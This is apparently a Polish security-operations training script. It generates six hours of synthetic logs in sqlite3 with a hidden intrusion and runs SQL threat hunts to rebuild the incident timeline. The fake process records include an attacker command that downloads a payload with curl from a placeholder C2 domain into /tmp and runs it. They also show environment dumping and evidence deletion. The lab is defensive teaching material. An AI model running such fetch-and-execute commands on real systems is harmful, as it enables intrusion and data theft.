"""Lab 26/12 (Boss): sześć godzin zmiany w SOC z ukrytym incydentem (czysty Python + sqlite3 jako mini-SIEM).

Zdarzenia są syntetyczne (ziarno 2612), 2026-12-16 08:00–14:00 UTC, pięć źródeł: web, proc, dns, flow, db.
Ukryty incydent: rozpoznanie → wykonanie kodu w sklep-api-1 → beacon → użycie konta raportowego → odczyt bazy → wyprowadzenie danych.
Mylące tropy: zgłoszony skaner, powłoka uruchamiana przez wdrożenie, monitoring co 60 s, nocna kopia przesunięta na rano.
Zegar serwera bazy późni się o 7 minut; przesunięcie wyznaczamy z połączeń zapisanych po obu stronach.
Uruchom: python -I ns26_12_boss_lab.py [--json] [--csv katalog]   (--csv zapisuje surowe zdarzenia do samodzielnej analizy)
"""
import csv
import json
import os
import random
import sqlite3
import statistics
import sys
from datetime import datetime, timedelta, timezone

sys.stdout.reconfigure(encoding="utf-8")
R = random.Random(2612)
T0 = datetime(2026, 12, 16, 8, tzinfo=timezone.utc)
KONIEC = 6 * 3600
ATAK, SKANER, C2 = "198.51.100.23", "10.20.9.9", "203.0.113.80"
DOMENA = "cdn-static-sync.example"
SPOZNIENIE = -420  # zegar db-01 pokazuje 7 minut mniej
TAB = {
    "web": "ts REAL, host TEXT, src TEXT, metoda TEXT, sciezka TEXT, kod INTEGER, bajty INTEGER",
    "proc": "ts REAL, host TEXT, rodzic TEXT, proces TEXT, polecenie TEXT, konto TEXT",
    "dns": "ts REAL, host TEXT, nazwa TEXT",
    "flow": "ts REAL, src TEXT, sport INTEGER, dst TEXT, dport INTEGER, bajty_out INTEGER",
    "db": "ts REAL, host TEXT, klient TEXT, sport INTEGER, konto TEXT, operacja TEXT, wierszy INTEGER",
}


def s(hms):
    g, m, x = (int(y) for y in hms.split(":"))
    return (g - 8) * 3600 + m * 60 + x


def generuj():
    D = {k: [] for k in TAB}
    hosty = ["sklep-api-1", "sklep-api-2"]
    sciezki = ["/api/produkty", "/api/koszyk", "/api/zamowienia", "/", "/api/login"]
    for _ in range(14000):
        kod = R.choices([200, 304, 404, 401, 500], [90, 5, 2.5, 2, 0.5])[0]
        D["web"].append((R.uniform(0, KONIEC), R.choice(hosty), f"192.0.2.{R.randint(1, 250)}", "GET" if R.random() < 0.8 else "POST", R.choice(sciezki), kod, R.randint(200, 40000)))
    nazwy = ["repo.example.com", "login.example.com", "api.platnosci.example", "ntp.example.com", "mail.example.com"]
    wszystkie = hosty + ["db-01", "ci-01"] + [f"lap-{i:03d}" for i in range(1, 31)]
    for _ in range(5000):
        D["dns"].append((R.uniform(0, KONIEC), R.choice(wszystkie), R.choice(nazwy)))
    for k in range(25):                       # rzadkie, ale zwyczajne domeny laptopów
        D["dns"].append((R.uniform(0, KONIEC), f"lap-{R.randint(1, 30):03d}", f"strona{k}.example.net"))
    port = 20000
    for _ in range(2400):                     # zwykłe połączenia aplikacji z bazą, widoczne po obu stronach
        t, h = R.uniform(0, KONIEC - 5), R.choice(hosty)
        port += 1
        D["flow"].append((t, h, port, "db-01", 5432, R.randint(500, 9000)))
        D["db"].append((t + R.uniform(0.002, 0.05) + SPOZNIENIE, "db-01", h, port, "sklep", R.choice(["SELECT", "INSERT", "UPDATE"]), R.randint(1, 40)))
    for k in range(3000):
        D["flow"].append((R.uniform(0, KONIEC), f"lap-{R.randint(1, 30):03d}", 50000 + k, f"192.0.2.{R.randint(1, 250)}", 443, R.randint(1000, 900000)))
    for _ in range(700):
        D["proc"].append((R.uniform(0, KONIEC), R.choice(wszystkie), R.choice(["systemd", "bash", "explorer.exe", "cron"]), R.choice(["python3", "grep", "chrome.exe", "java"]), "zwykłe", "użytkownik"))

    # --- mylące tropy ---
    for k in range(400):                      # zgłoszony skaner podatności
        D["web"].append((s("08:30:00") + k * 0.8, "sklep-api-2", SKANER, "GET", f"/skan/{k}", 404, 180))
    for h in hosty:                           # wdrożenie: powłoka z agenta CI, nie z java
        D["proc"].append((s("09:05:00") + R.random(), h, "ci-agent", "sh", "sh -c ./restart.sh", "deploy"))
    for k in range(KONIEC // 60):             # monitoring co 60 s do znanego adresu
        for h in hosty:
            D["flow"].append((k * 60 + R.uniform(0, 1), h, 40000 + k, "192.0.2.10", 443, R.randint(380, 420)))
    for k in range(12):                       # kopia bazy przesunięta na rano (zgłoszenie)
        D["flow"].append((s("08:10:00") + k * 90, "db-01", 30000 + k, "10.20.7.7", 443, 400_000_000))
    D["db"].append((s("08:09:30") + SPOZNIENIE, "db-01", "db-01", 0, "kopia", "COPY", 180000))

    # --- incydent (czas prawdziwy) ---
    for k in range(90):
        D["web"].append((s("09:12:00") + k * 4, "sklep-api-1", ATAK, "GET", R.choice(["/actuator/", "/.git/", "/backup/", "/admin/"]) + str(k), 404, 180))
    D["web"].append((s("09:41:07"), "sklep-api-1", ATAK, "POST", "/api/import", 500, 912))
    for t, pr, pol in [("09:41:08", "sh", "sh -c id"), ("09:41:40", "sh", "sh -c env"), ("09:43:15", "sh", "sh -c curl -o /tmp/.s https://" + DOMENA + "/s")]:
        D["proc"].append((s(t), "sklep-api-1", "java", pr, pol, "app"))
    D["proc"].append((s("09:43:30"), "sklep-api-1", "sh", "/tmp/.s", "/tmp/.s", "app"))
    t = s("09:43:31")
    D["dns"].append((s("09:43:15"), "sklep-api-1", DOMENA))
    while t < s("12:20:00"):                  # beacon co ok. 60 s z losowym odchyleniem
        D["dns"].append((t, "sklep-api-1", DOMENA))
        D["flow"].append((t + 0.1, "sklep-api-1", 45000 + int(t) % 9000, C2, 443, R.randint(300, 600)))
        t += R.uniform(52, 68)
    for k, (t, op, w) in enumerate([("10:20:05", "LOGOWANIE", 0), ("10:21:00", "SELECT", 120), ("10:24:00", "SELECT", 48000), ("10:31:00", "SELECT", 48000), ("10:38:00", "SELECT", 46210)]):
        D["flow"].append((s(t), "sklep-api-1", 61000 + k, "db-01", 5432, 2400))
        D["db"].append((s(t) + 0.02 + SPOZNIENIE, "db-01", "sklep-api-1", 61000 + k, "raport", op, w))
    for k in range(20):                       # wyprowadzenie danych: 20 porcji
        D["flow"].append((s("10:45:00") + k * 75 + R.uniform(0, 10), "sklep-api-1", 62000 + k, C2, 443, R.randint(2_000_000, 2_600_000)))
    D["proc"].append((s("11:15:00"), "sklep-api-1", "/tmp/.s", "sh", "sh -c rm -f /tmp/eksport.gz", "app"))
    # konto raportowe pracuje zwykle z serwera raportów
    for k in range(6):
        D["db"].append((k * 3600 + 300 + SPOZNIENIE, "db-01", "raporty-01", 33000 + k, "raport", "SELECT", R.randint(800, 1500)))
    return {k: sorted(v) for k, v in D.items()}


ZAPYTANIA = {
    "H1 skan 404": ("web", "SELECT src, COUNT(*) AS n FROM web WHERE kod = 404 GROUP BY src HAVING n >= 50 ORDER BY n DESC"),
    "H2 powłoka z java": ("proc", "SELECT ts, host, polecenie FROM proc WHERE rodzic = 'java' AND proces IN ('sh','bash') ORDER BY ts"),
    "H3 każda powłoka sh": ("proc", "SELECT host, rodzic, COUNT(*) AS n FROM proc WHERE proces = 'sh' GROUP BY host, rodzic ORDER BY n DESC"),
    "H4 rzadka domena serwera": ("dns", "SELECT nazwa, COUNT(DISTINCT host) AS hostow, COUNT(*) AS n FROM dns GROUP BY nazwa HAVING hostow = 1 AND MIN(host) NOT LIKE 'lap-%'"),
    "H5 beacon": ("flow", """WITH d AS (SELECT src, dst, ts - LAG(ts) OVER (PARTITION BY src, dst ORDER BY ts) AS odstep FROM flow WHERE dport = 443 AND bajty_out < 1000)
SELECT src, dst, COUNT(odstep) AS n, AVG(odstep) AS sr, SQRT(AVG(odstep*odstep) - AVG(odstep)*AVG(odstep)) AS odch
FROM d GROUP BY src, dst HAVING n >= 50 AND odch < 15 ORDER BY odch DESC"""),
    "H6 konto z nowego hosta": ("db", "SELECT konto, klient, COUNT(*) AS n, SUM(wierszy) AS wierszy FROM db WHERE konto = 'raport' GROUP BY konto, klient ORDER BY wierszy DESC"),
    "H7 duży transfer na zewnątrz": ("flow", "SELECT src, dst, SUM(bajty_out) AS b FROM flow WHERE src NOT LIKE 'lap-%' AND dport = 443 GROUP BY src, dst HAVING b > 10000000 ORDER BY b DESC"),
}


def godz(t):
    return (T0 + timedelta(seconds=t)).strftime("%H:%M:%S")


def main():
    D = generuj()
    if "--csv" in sys.argv:
        kat = sys.argv[sys.argv.index("--csv") + 1]
        os.makedirs(kat, exist_ok=True)
        for k, v in D.items():
            with open(os.path.join(kat, k + ".csv"), "w", newline="", encoding="utf-8") as f:
                w = csv.writer(f)
                w.writerow([x.split()[0] for x in TAB[k].split(", ")])
                w.writerows([((T0 + timedelta(seconds=x[0])).isoformat(timespec="milliseconds"),) + x[1:] for x in v])
    db = sqlite3.connect(":memory:")
    for k, kol in TAB.items():
        db.execute(f"CREATE TABLE {k}({kol})")
        db.executemany(f"INSERT INTO {k} VALUES({','.join('?' * len(D[k][0]))})", D[k])
    q = {}
    for n, (_, sql) in ZAPYTANIA.items():
        q[n] = [list(x) for x in db.execute(sql)]
    # przesunięcie zegara: to samo połączenie (host, port źródłowy) po obu stronach
    roznice = [x[0] for x in db.execute("SELECT d.ts - f.ts FROM db d JOIN flow f ON f.src = d.klient AND f.sport = d.sport AND f.dst = 'db-01' AND f.dport = 5432")]
    przes = statistics.median(roznice)
    popr = -przes

    def jeden(sql):
        return db.execute(sql).fetchone()[0]
    login_db = jeden("SELECT ts FROM db WHERE konto='raport' AND operacja='LOGOWANIE'")
    pierwszy_flow = jeden("SELECT MIN(ts) FROM flow WHERE src='sklep-api-1' AND sport=61000")
    odczyt_ost = jeden("SELECT MAX(ts) FROM db WHERE konto='raport' AND klient='sklep-api-1'")
    os_czasu = [
        (jeden(f"SELECT MIN(ts) FROM web WHERE src='{ATAK}'"), "web", "początek rozpoznania z " + ATAK),
        (jeden(f"SELECT ts FROM web WHERE src='{ATAK}' AND metoda='POST'"), "web", "POST /api/import, kod 500"),
        (jeden("SELECT MIN(ts) FROM proc WHERE rodzic='java' AND proces='sh'"), "proc", "java uruchamia sh"),
        (jeden("SELECT ts FROM proc WHERE polecenie='sh -c env'"), "proc", "odczyt zmiennych środowiska"),
        (jeden("SELECT ts FROM proc WHERE proces='/tmp/.s'"), "proc", "uruchomienie pobranego pliku /tmp/.s"),
        (jeden(f"SELECT MIN(ts) FROM flow WHERE dst='{C2}'"), "flow", "pierwszy beacon do " + C2),
        (login_db + popr, "db*", "logowanie konta raport z sklep-api-1"),
        (jeden("SELECT MIN(ts) FROM db WHERE konto='raport' AND klient='sklep-api-1' AND wierszy>10000") + popr, "db*", "pierwszy duży odczyt klientów"),
        (odczyt_ost + popr, "db*", "ostatni duży odczyt"),
        (jeden(f"SELECT MIN(ts) FROM flow WHERE dst='{C2}' AND bajty_out>1000000"), "flow", "początek wyprowadzania danych"),
        (jeden(f"SELECT MAX(ts) FROM flow WHERE dst='{C2}' AND bajty_out>1000000"), "flow", "ostatnia duża porcja"),
        (jeden("SELECT ts FROM proc WHERE polecenie LIKE '%eksport.gz'"), "proc", "usunięcie /tmp/eksport.gz"),
        (jeden(f"SELECT MAX(ts) FROM dns WHERE nazwa='{DOMENA}'"), "dns", "ostatni beacon w danych"),
    ]
    os_czasu.sort()
    beacon = next(x for x in q["H5 beacon"] if x[1] == C2)
    wynik = {
        "zdarzen": {k: len(v) for k, v in D.items()}, "razem": sum(len(v) for v in D.values()), "wyniki": q,
        "sql": {n: x[1] for n, x in ZAPYTANIA.items()},
        "zegar": {"par": len(roznice), "przesuniecie_s": round(przes, 2), "login_w_db": godz(login_db), "login_w_flow": godz(pierwszy_flow), "login_poprawiony": godz(login_db + popr)},
        "os": [[godz(t), z, o] for t, z, o in os_czasu],
        "wiersze": jeden("SELECT SUM(wierszy) FROM db WHERE konto='raport' AND klient='sklep-api-1'"),
        "duze_odczyty": [x[0] for x in db.execute("SELECT wierszy FROM db WHERE konto='raport' AND wierszy>10000 ORDER BY ts")],
        "wyslano_mb": round(jeden(f"SELECT SUM(bajty_out) FROM flow WHERE dst='{C2}'") / 1e6, 1),
        "beacon": {"n": beacon[2], "srednia": round(beacon[3], 1), "odchylenie": round(beacon[4], 1)},
        "minuty": {"rce_do_odczytu": round((os_czasu_t(os_czasu, "pierwszy duży") - os_czasu_t(os_czasu, "java")) / 60, 1),
                   "rce_do_wycieku": round((os_czasu_t(os_czasu, "początek wypro") - os_czasu_t(os_czasu, "java")) / 60, 1),
                   "rce_do_ostatniej_porcji": round((os_czasu_t(os_czasu, "ostatnia duża") - os_czasu_t(os_czasu, "java")) / 60, 1)},
        "incydent_zdarzen": sum(1 for x in D["web"] if x[2] == ATAK) + sum(1 for x in D["proc"] if x[2] in ("java", "/tmp/.s") and x[3] == "sh") + 1
        + sum(1 for x in D["dns"] if x[2] == DOMENA) + sum(1 for x in D["flow"] if x[3] == C2 or 61000 <= x[2] < 61005 and x[3] == "db-01")
        + sum(1 for x in D["db"] if x[4] == "raport" and x[2] == "sklep-api-1"),
    }
    db.close()
    if "--json" in sys.argv:
        print(json.dumps(wynik, ensure_ascii=False))
        return
    for k, v in wynik.items():
        print(k, json.dumps(v, ensure_ascii=False))


def os_czasu_t(o, pocz):
    return next(t for t, _, x in o if x.startswith(pocz))


if __name__ == "__main__":
    main()
